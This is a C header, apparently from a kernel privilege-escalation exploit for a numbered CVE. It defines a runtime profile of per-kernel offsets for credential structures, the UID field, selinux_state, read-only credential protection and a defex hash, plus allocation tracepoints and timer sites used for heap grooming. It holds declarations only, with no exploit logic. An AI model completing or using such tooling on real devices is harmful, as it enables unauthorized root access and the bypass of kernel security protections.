#ifndef RMGU_CVE98260_PROFILE_H
#define RMGU_CVE98260_PROFILE_H

#include <sys/utsname.h>

/*
 * Runtime profile loaded from the SHA-256-verified file passed in
 * CVE98260_PROFILE. There are no compiled fallback offsets: every numeric
 * and identity field must be present and match the running kernel.
 */
struct cve98260_profile {
    char release[256];
    char label[128];
    char version[256];
    int verified;
    unsigned trace_kmem_alloc;
    unsigned trace_kmalloc;
    unsigned trace_mm_page_free;
    unsigned trace_mm_page_alloc;
    unsigned long long timer_site;
    unsigned long long timer_low21;
    unsigned long long timer_alloc;
    unsigned long long cred_low21;
    unsigned long long cred_req;
    unsigned long long cred_alloc;
    unsigned long long selinux_state;
    unsigned int cred_uid_off;
    unsigned int kdp_ro_cred;
    unsigned long long defex_creds_fast_hash;
};

extern const struct cve98260_profile *cve98260_active_profile;

/* Returns the validated singleton or NULL (never falls back). */
const struct cve98260_profile *cve98260_profile_load(void);

#endif
